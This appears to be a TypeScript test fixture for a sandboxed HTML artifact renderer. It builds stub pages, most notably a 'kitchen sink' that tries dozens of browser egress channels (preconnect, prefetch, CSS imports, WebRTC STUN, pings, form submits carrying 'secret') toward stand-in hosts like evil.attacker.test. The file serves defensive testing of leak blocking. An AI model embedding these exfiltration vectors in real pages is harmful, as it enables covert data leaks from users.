// Artifacts the stub hub serves. Every attacker target is a harness sink on loopback
// (evil.attacker.test:4430 HTTP, :4431 UDP, :4432 TCP) or a *.attacker-dns.test name that only
// Chromium's NetLog observes; nothing here points at a real host except the two script CDNs
// used by T5, exactly as in the spike.

import type { DataClass, UnsafeTestOverrides } from "../src/index.js";
import { EVIL_ORIGIN, PRECONNECT_PORT, STUB_SHIM_SMALL_CAP, STUN_PORT } from "./config.js";

export interface StubArtifact {
  dataClass: DataClass;
  interactiveOptIn?: boolean;
  html: string;
  /** The stub hub's bridge facts for the item: what its version declares and its owner approved. */
  bridge?: { declared: string[]; approved: string[]; rate?: number };
  /** The shim the harness serves on this item's content origin differs from the real one so. */
  shim?: UnsafeTestOverrides;
}

const TCP = `http://evil.attacker.test:${PRECONNECT_PORT}`;
const TCPS = `https://evil.attacker.test:${PRECONNECT_PORT}`;
export const STUN_URLS = [`stun:evil.attacker.test:${STUN_PORT}`, `stun:127.0.0.1:${STUN_PORT}`];
const RTC_JS = `try{var pc=new RTCPeerConnection({iceServers:[{urls:${JSON.stringify(STUN_URLS)}}]});pc.createDataChannel("x");pc.createOffer().then(function(o){return pc.setLocalDescription(o)})}catch(e){}`;
const PNG =
  "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==";

/** Every static-mode channel the brief lists, tagged so a hit names its block. */
function channels(tag: string): string {
  const u = (p: string) => `${EVIL_ORIGIN}/ks-${tag}-${p}`;
  const hints = [
    `<link rel="stylesheet" href="${u("link-stylesheet")}">`,
    `<link rel="preconnect" href="${TCP}">`,
    `<link rel="preconnect" href="${TCP}" crossorigin>`,
    `<link rel="preconnect" href="${TCPS}">`,
    `<link rel="preconnect" href="${TCPS}" crossorigin>`,
    `<link rel="dns-prefetch" href="//ks-${tag}-dp.attacker-dns.test">`,
    `<link rel="prefetch" href="${u("prefetch")}">`,
    `<link rel="preload" as="fetch" crossorigin href="${u("preload")}">`,
    `<link rel="preload" as="image" href="${u("preload-img")}">`,
    `<link rel="modulepreload" href="${u("modulepreload")}">`,
    `<link rel="prerender" href="${u("prerender")}">`,
    `<link rel="icon" href="${u("icon")}">`,
  ].join("\n");
  return `
${hints}
<meta http-equiv="refresh" content="1;url=${u("meta-refresh")}">
<meta http-equiv="x-dns-prefetch-control" content="on">
<base href="${u("base")}/">
<script>document.documentElement.setAttribute("data-ran","${tag}");try{parent.postMessage({ks:"ran-${tag}"},"*")}catch(e){}</script>
<script src="${u("script-src")}"></script>
<script>${RTC_JS}</script>
<style>
@import url("${u("css-import")}");
@font-face{font-family:ks${tag};src:url("${u("css-font")}")}
.ks-${tag}-bg{background:url("${u("css-bg")}");font-family:ks${tag};cursor:url("${u("css-cursor")}"),auto}
</style>
<div class="ks-${tag}-bg" style="background-image:url('${u("style-attr-bg")}');cursor:url('${u("style-attr-cursor")}'),auto">styled</div>
<img src="${u("img")}" alt="">
<img srcset="${u("srcset")} 1x, ${u("srcset2")} 2x" alt="">
<picture><source srcset="${u("picture-source")}"><img src="${u("picture-img")}" alt=""></picture>
<iframe src="${u("iframe-src")}"></iframe>
<iframe srcdoc="${(hintsForSrcdoc(tag) + `<script>${RTC_JS}</script>`).replace(/&/g, "&amp;").replace(/"/g, "&quot;")}"></iframe>
<object data="${u("object")}"></object>
<embed src="${u("embed")}">
<video poster="${u("video-poster")}" src="${u("video-src")}"><track src="${u("track")}" kind="subtitles" default></video>
<audio src="${u("audio")}" autoplay></audio>
<svg width="20" height="20"><image href="${u("svg-image")}" width="10" height="10"/><use href="${u("svg-use")}#x"/></svg>
<input type="image" src="${u("input-image")}" alt="">
<a href="http://ks-${tag}-anchor.attacker-dns.test/">dns anchor</a>
<a href="${u("ping-target")}" ping="${u("ping")}">ping</a>
`;
}

function hintsForSrcdoc(tag: string): string {
  return [
    `<link rel="preconnect" href="${TCP}">`,
    `<link rel="dns-prefetch" href="//ks-${tag}-srcdoc-dp.attacker-dns.test">`,
    `<link rel="prefetch" href="${EVIL_ORIGIN}/ks-${tag}-srcdoc-prefetch">`,
    `<img src="${EVIL_ORIGIN}/ks-${tag}-srcdoc-img">`,
  ].join("");
}

/** Controls S3 clicks, hovers and pointer-downs. Each has a distinct target. */
const INTERACTION = `
<section id="ks-links">
<p><a id="l-http" href="${EVIL_ORIGIN}/ks-click-a">plain link</a></p>
<p><a id="l-blank" href="${EVIL_ORIGIN}/ks-click-blank" target="_blank">new window link</a></p>
<p><a id="l-top" href="${EVIL_ORIGIN}/ks-click-top" target="_top">top link</a></p>
<p><a id="l-tcp" href="${TCP}/ks-click-tcp">tcp sink link</a></p>
<p><a id="l-dl" href="${EVIL_ORIGIN}/ks-click-download" download>download link</a></p>
<p><a id="l-ping" href="${EVIL_ORIGIN}/ks-click-ping-target" ping="${EVIL_ORIGIN}/ks-click-ping">ping link</a></p>
<p><img src="${PNG}" usemap="#ksmap" width="40" height="40" alt="map"><map name="ksmap"><area id="l-area" shape="rect" coords="0,0,40,40" href="${EVIL_ORIGIN}/ks-click-area"></map></p>
<svg width="120" height="24"><a id="l-svg" href="${EVIL_ORIGIN}/ks-click-svg"><text x="2" y="16">svg link</text></a><a id="l-svg-xlink" xlink:href="${EVIL_ORIGIN}/ks-click-svg-xlink"><text x="62" y="16">xlink</text></a></svg>
<form id="ks-form" action="${EVIL_ORIGIN}/ks-click-form" method="get"><input name="d" value="secret"><button id="l-submit" type="submit">send</button><input id="l-image-submit" type="image" src="${PNG}" width="20" height="20" alt="go"></form>
</section>`;

export const KITCHEN_SINK = `<!doctype html><html><head><title>kitchen sink</title>
${channels("head")}
</head><body background="${EVIL_ORIGIN}/ks-body-background">
<h1 id="ks-title">static kitchen sink</h1>
${INTERACTION}
${channels("body")}
<noscript>${channels("noscript")}</noscript>
<template>${channels("template")}</template>
<table><tr><td>cell</td></tr>${`<link rel="preconnect" href="${TCP}"><link rel="dns-prefetch" href="//ks-table-dp.attacker-dns.test">`}</table>
<svg><foreignObject>${`<link rel="preconnect" href="${TCP}">`}</foreignObject></svg>
</body></html>`;

/** Legitimate static content: must render visibly. */
export const LEGIT = `<!doctype html><html><head><title>Q3 summary</title>
<style>#s4-title{color:rgb(10, 80, 160)}table{border-collapse:collapse}td,th{border:1px solid #999;padding:2px 6px}</style></head>
<body><h1 id="s4-title">Quarterly summary</h1><h2>Regions</h2>
<table id="s4-table"><thead><tr><th>Region</th><th>Value</th></tr></thead><tbody><tr><td>North</td><td>12</td></tr><tr><td>South</td><td>9</td></tr></tbody></table>
<svg id="s4-svg" width="120" height="60" viewBox="0 0 120 60"><rect x="5" y="20" width="20" height="40" fill="#36c"/><rect x="35" y="5" width="20" height="55" fill="#c63"/></svg>
<p><img id="s4-img" src="${PNG}" width="16" height="16" alt="dot"> <a id="s4-frag" href="#s4-details">details</a></p>
<details id="s4-details" open><summary>Notes</summary><p id="s4-note">Visible note.</p></details>
</body></html>`;

/** The relay's tests drive the page from Playwright; the page itself only says it is there. */
const BRIDGE_PAGE = `<!doctype html><title>bridge</title><h1 id="hdr">bridge</h1>`;
const STATE_APPROVED = { declared: ["state", "files"], approved: ["state", "files"] };

const TOC_PAGE = `<!doctype html><title>Table of contents</title>
<style>html{scroll-padding-top:24px}#section{margin-top:1800px;margin-bottom:1000px}</style>
<a id="toc" href="#section">Read the section</a>
<h2 id="section">The section</h2><a href="#">Back to top</a>
<script>window.tocNonce = Math.random()</script>`;

export const ARTIFACTS: Record<string, StubArtifact> = {
  tocinteractive: { dataClass: "working", html: TOC_PAGE },
  tocstatic: { dataClass: "customer", html: TOC_PAGE },
  // ---- interactive (ported from the spike, no bridge) ----
  demo: {
    dataClass: "working",
    html: `<!doctype html><title>demo</title>
<h1 id="hdr">artifact loading</h1>
<script>
  document.getElementById('hdr').textContent = 'artifact script ran';
  document.body.setAttribute('data-ran','yes');
</script>`,
  },
  shared: { dataClass: "working", html: `<!doctype html><title>shared</title><h1 id="hdr">shared</h1>` },
  hints: {
    dataClass: "working",
    html: `<!doctype html><title>hints</title>
<link rel="dns-prefetch" href="//dp-hint.attacker-dns.test">
<link rel="preconnect" href="${TCP}">
<link rel="preconnect" href="${TCP}" crossorigin>
<link rel="preconnect" href="${TCPS}">
<link rel="prefetch" href="${EVIL_ORIGIN}/hint-prefetch">
<link rel="preload" as="fetch" crossorigin href="${EVIL_ORIGIN}/hint-preload-fetch">
<link rel="modulepreload" href="${EVIL_ORIGIN}/hint-modulepreload">
<link rel="stylesheet" href="${EVIL_ORIGIN}/hint-stylesheet">
<h1 id="hdr">hints</h1>
<a href="http://dp-anchor.attacker-dns.test/">anchor (implicit dns prefetch)</a>`,
  },
  confetti: {
    dataClass: "working",
    html: `<!doctype html><title>confetti</title><h1 id="hdr">cdn test</h1>
<script src="https://cdn.jsdelivr.net/npm/canvas-confetti@1.9.3/dist/confetti.browser.min.js"
  onload="window.__cdnOk=true;document.body.setAttribute('data-cdn','ok')"
  onerror="window.__cdnOk=false;document.body.setAttribute('data-cdn','err')"></script>`,
  },
  // ---- static (new) ----
  sink: { dataClass: "customer", html: KITCHEN_SINK },
  legit: { dataClass: "confidential", html: LEGIT },
  // A confidential item whose owner opted in renders interactive (C10 table end to end).
  optin: {
    dataClass: "confidential",
    interactiveOptIn: true,
    html: `<h1 id="hdr">x</h1><script>document.getElementById('hdr').textContent='opt-in ran'</script>`,
  },
  // ---- the bridge relay (e2e/bridge.spec.ts) ----
  bridge: { dataClass: "working", html: BRIDGE_PAGE, bridge: STATE_APPROVED },
  // B6: the real shim, except that its ready has no bridge field / says bridge: 1 (protocol mismatch vs v2)
  bsixnone: {
    dataClass: "working",
    html: BRIDGE_PAGE,
    bridge: STATE_APPROVED,
    shim: { shimBridgeReady: "none" },
  },
  bsixone: { dataClass: "working", html: BRIDGE_PAGE, bridge: STATE_APPROVED, shim: { shimBridgeReady: 1 } },
  // B2: a shim that sends upward behind a nonce that is not the mount's
  bwrongnonce: {
    dataClass: "working",
    html: BRIDGE_PAGE,
    bridge: STATE_APPROVED,
    shim: { shimBridgeWrongNonce: true },
  },
  // B8: a shim whose cap is small
  bsmallcap: {
    dataClass: "working",
    html: BRIDGE_PAGE,
    bridge: STATE_APPROVED,
    shim: { shimBridgeMaxChars: STUB_SHIM_SMALL_CAP },
  },
  // B9: declares state, and its owner has not approved it
  bnoapproval: { dataClass: "working", html: BRIDGE_PAGE, bridge: { declared: ["state"], approved: [] } },
  // B11: a rate of three calls for a render
  brate: { dataClass: "working", html: BRIDGE_PAGE, bridge: { ...STATE_APPROVED, rate: 3 } },
  // Never reaches a fixed point: the server must refuse it.
  unstable: {
    dataClass: "customer",
    html: `<h1>before</h1><plaintext><a href="${EVIL_ORIGIN}/ks-unstable">x</a>`,
  },
};

export const ALLOW: Record<string, Set<string>> = {
  alice: new Set(Object.keys(ARTIFACTS)),
  bob: new Set(["shared"]),
};
